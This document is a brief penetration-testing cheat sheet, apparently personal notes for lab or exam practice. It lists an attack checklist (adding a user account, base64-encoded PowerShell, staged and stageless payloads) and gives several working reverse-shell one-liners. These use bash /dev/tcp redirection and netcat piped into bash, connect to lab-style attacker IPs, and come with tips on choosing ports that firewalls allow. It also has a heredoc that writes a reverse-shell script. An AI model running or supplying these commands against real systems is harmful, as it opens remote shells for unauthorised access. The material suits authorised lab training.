### **Checklist**
- [ ] **Add User Account**
- [ ] **Powershell Base64 Enc**
- [ ] **Always Use Ports 80, Web Ports and what is open that will allow inbound connections**
- [ ] **Stageless/ Staged Payload**
- [ ] **Use tcpdump to check payload injection**

#### **Reverse Shell Generator**

- Use tools like [revshells](https://www.revshells.com/).

```
bash -c "bash -i >& /dev/tcp/10.10.14.87/80 0>&1"
```


```
/usr/bin/bash -c '/usr/bin/bash -i >& /dev/tcp/192.168.45.223/135 0>&1'
```

```
bash -c \\'exec bash -i >& /dev/tcp/192.168.45.184/4444 0>&1\\'
```

Interesting Shell 

```
nc -lvnp 9001 < shell.sh
```
```
|netcat 192.168.45.236 9001|bash
```

**Some times the rev shell ip only works for certain points 443/80 if blocked by firewall
**Check Open Ports/Closed Ports to see

```
cat > shell.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/192.168.45.184/6666 0>&1
EOF
chmod +x shell.sh
```

